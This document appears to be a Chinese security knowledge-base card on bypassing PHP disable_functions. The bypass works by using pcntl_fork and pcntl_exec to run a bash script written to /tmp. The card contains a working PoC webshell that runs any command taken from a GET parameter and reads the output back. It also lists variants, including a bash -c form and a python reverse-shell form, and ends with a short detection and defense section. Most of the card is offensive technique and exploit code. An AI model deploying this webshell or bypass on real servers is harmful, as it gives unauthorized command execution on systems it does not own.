---
id: web-php-rce-disable-functions-pcntl-fork-exec-script-file-output
title: PHP disable_functions 绕过：漏禁 pcntl 时 pcntl_fork 子进程 pcntl_exec 执行落盘 bash 脚本，重定向输出文件后读回命令回显
type: scenario
domain: web
path: web/php/rce
technique: php-disable-functions-pcntl-fork-exec-script-file-output-capture
tags:
- php
- rce
- disable-functions
- pcntl
- pcntl-exec
- pcntl-fork
- bypass
- command-execution
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1458
  verified_at: '2026-12-21T06:13:08+08:00'
  notes: 已对照原文核对：原文 disable_functions 黑名单（passthru…stream_socket_server，漏 pcntl）、#!/usr/bin/env bash + $_GET[x] 写 /tmp/exec、chmod 0777、pcntl_fork 子进程 pcntl_exec、父进程 echo case 1 均与卡片一致；原文 file_get_contents 写在 fork 之前属时序错误，卡内已改为执行后读取并注明。dedup_review 核对成立：与 pcntl_exec python 反弹 shell 卡（不 fork、exec 后进程被替换无回显）及哥斯拉降级链卡（payload 内置档位、无独立 PoC）在触发条件/过程/PoC 上明显不同，保留。
url: /docs/web/php/rce/web-php-rce-disable-functions-pcntl-fork-exec-script-file-output/
draft: false
kb_aliases:
- pcntl_fork pcntl_exec 绕过 disable_functions
- pcntl_exec 执行 bash 脚本
- disable_functions 漏网 pcntl
- pcntl_fork 命令回显
- PHP pcntl_exec 写脚本 命令执行
- disable_functions 绕过 pcntl
---

## 一句话结论

`disable_functions` 列了 passthru/exec/system/shell_exec/proc_open/popen 等几乎全部命令执行函数，却漏掉 pcntl 扩展的 `pcntl_exec()`（也未禁 `pcntl_fork`）时，可用 `pcntl_fork()` 派生子进程，在子进程里 `pcntl_exec()` 执行事先写到磁盘的 bash 脚本：脚本首行 shebang 调起 bash 跑攻击者命令并把输出重定向到 `/tmp/output.txt`，父进程继续完成 HTTP 响应，服务端再 `file_get_contents` 读回输出文件，从而在被禁函数环境下拿到命令执行与回显。

## 原理

- **disable_functions 只按函数名禁用**：原文给出的典型黑名单是 `passthru exec system chroot chgrp chown shell_exec proc_open proc_get_status popen ini_alter ini_restore dl openlog syslog readlink symlink popepassthru stream_socket_server`，覆盖了全部常规命令执行函数，但黑名单里没有 pcntl 扩展提供的 `pcntl_exec` / `pcntl_fork`——"漏了一个 pcntl"。
- **pcntl_exec 是 execve 封装**：`pcntl_exec(string $path, array $args = [], array $env = [])` 直接以 execve 机制把当前进程映像替换为指定程序，不经过 PHP 命令执行函数的封装，因此 system/exec 被禁对它毫无约束；只要函数自身不在 disable_functions 中即可用。
- **为什么要 pcntl_fork**：`pcntl_exec` 成功后原 PHP 进程映像被替换，后续 PHP 语句不会执行、HTTP 响应也发不出去。`pcntl_fork()` 在子进程返回 0、在父进程返回子进程 PID：让子进程去 `pcntl_exec` 执行脚本，父进程照常走完请求并返回，Web 请求不会因进程被替换而中断。
- **为什么要落盘脚本**：`pcntl_exec` 的 argv 是数组、不经过 shell 解析，管道/重定向等 shell 语法无法直接在参数里表达。把 `#!/usr/bin/env bash` + 攻击者命令 + `> /tmp/output.txt` 写入可写目录并 `chmod 0777`，再 `pcntl_exec` 指向该文件，Linux 内核按 shebang 交给 bash 解释执行，等价于 `bash -c "<命令>"`；同时 `> /tmp/output.txt` 把命令输出落到文件，PHP 侧用未被禁的 `file_get_contents` 读回即得回显。
- **前提**：Linux（pcntl 是 Unix 扩展）+ pcntl 扩展已启用 + `pcntl_exec`、`pcntl_fork` 未被禁用 + 可写目录（如 /tmp）且 `file_put_contents`/`chmod`/`file_get_contents` 可用（通常不在黑名单内）。
- **时序注意**：原文代码把 `file_get_contents('/tmp/output.txt')` 写在 fork 之前，只能读到上一次请求的残留输出；实际应先触发执行，再 `pcntl_waitpid` 等待子进程结束（或发第二次请求）后读取输出文件。

## 触发条件

- 目标为 Linux PHP 环境，pcntl 扩展已启用（phpinfo 可见 pcntl 段）；
- `disable_functions` 禁用了 system/exec/shell_exec/passthru/popen/proc_open 等常规命令函数，但未列 `pcntl_exec`、`pcntl_fork`；
- 已存在任意 PHP 代码执行点（webshell、模板注入、eval 等）可调用任意 PHP 函数；
- 存在可写目录可写入脚本并 chmod，`file_put_contents`/`chmod`/`file_get_contents` 未被禁用；
- 不依赖回连网络（输出写文件读回）。

## 利用步骤

1. 通过 phpinfo() 或函数测试确认：pcntl 扩展存在，disable_functions 里没有 `pcntl_exec` / `pcntl_fork`。
2. 向可写路径（如 `/tmp/exec`）写入脚本：`#!/usr/bin/env bash\n<命令> > /tmp/output.txt\n`，并 `chmod($path, 0777)`。
3. `pcntl_fork()`：子进程（返回 0）调用 `pcntl_exec('/tmp/exec')` 执行脚本；父进程正常返回响应。
4. 等子进程执行完毕后（`pcntl_waitpid` 或第二次请求）`file_get_contents('/tmp/output.txt')` 读回命令输出。

## PoC

```php
<?php
header("Content-Type: text/plain");
$cmd = "/tmp/exec";
$script = "#!/usr/bin/env bash\n" . $_GET['x'] . " > /tmp/output.txt\n";
file_put_contents($cmd, $script);
chmod($cmd, 0777);

if (pcntl_fork() === 0) {   // 子进程：execve 执行 bash 脚本，输出重定向到 /tmp/output.txt
    pcntl_exec($cmd);
    exit(0);
}
// 父进程：请求正常结束（原文另一分支 echo "case 1"）
echo "forked, see /tmp/output.txt";
```

请求 `?x=id` 后（等待子进程完成）读取输出文件：

```php
<?php echo file_get_contents("/tmp/output.txt");
```

说明：原文 PoC 将 `file_get_contents($cd)` 放在 fork 之前，此处在卡中改为执行后再读；也可用 `pcntl_waitpid(-1, $st)` 等待后在同一次请求内回显。

## 变体与关联

- **不落盘变体**：`pcntl_exec('/bin/bash', array('-c', $cmd))`，argv 数组直接交给 bash -c。
- **反连变体**：`pcntl_exec('/usr/bin/python', array('-c', '…反弹 shell…'))`，不返回请求流程（见关联卡）。
- **回显变体**：输出文件写到 Web 可访问目录直接 HTTP 读取，省掉 file_get_contents。
- **关联**：[[web-php-rce-disable-functions-pcntl-exec-python-reverse-shell]]（同 sink `pcntl_exec`：那张卡是不 fork、直接 exec python 起反弹 shell 的用法；本卡用 `pcntl_fork` 保留父进程请求 + 落盘 bash 脚本 + 输出重定向文件读回命令回显）、[[web-php-rce-godzilla-payload-command-exec-fallback-chain]]（pcntl_exec 作为命令执行回退链一环）、[[web-php-rce-yii-menu-href-expression-eval-disable-functions-bypass]]、[[web-php-rce-disable-functions-ffi-cdef-system]]、[[web-php-rce-disable-functions-ld-preload]]、[[web-php-rce-disable-functions-windows-com-wscript-shell]]（同主题其它漏网函数/扩展绕过）。
- **边界**：pcntl 扩展未启用或 `pcntl_exec`/`pcntl_fork` 被禁即失效；Windows 无 pcntl；open_basedir 限制 /tmp 时需另找可写目录。

## 检测与防御

- **防御**：disable_functions 把 `pcntl_exec`、`pcntl_fork`（及 pcntl 系列其它函数）一并禁用；不需要 pcntl 扩展就不安装；open_basedir 收窄可写目录并禁用非必需的 `file_put_contents`/`chmod`。
- **检测**：webshell 特征出现 `file_put_contents` 写脚本 + `chmod(..., 0777)` + `pcntl_fork()`/`pcntl_exec()` 组合；auditd/EDR 监控 php-fpm 进程 execve 拉起 /tmp 下新写入的脚本；监控 /tmp 出现 0777 可执行脚本文件。
- **审计**：phpinfo 核对 disable_functions 是否遗漏 pcntl_exec、putenv、dl、mail、imap_open、error_log 等常见漏网函数。
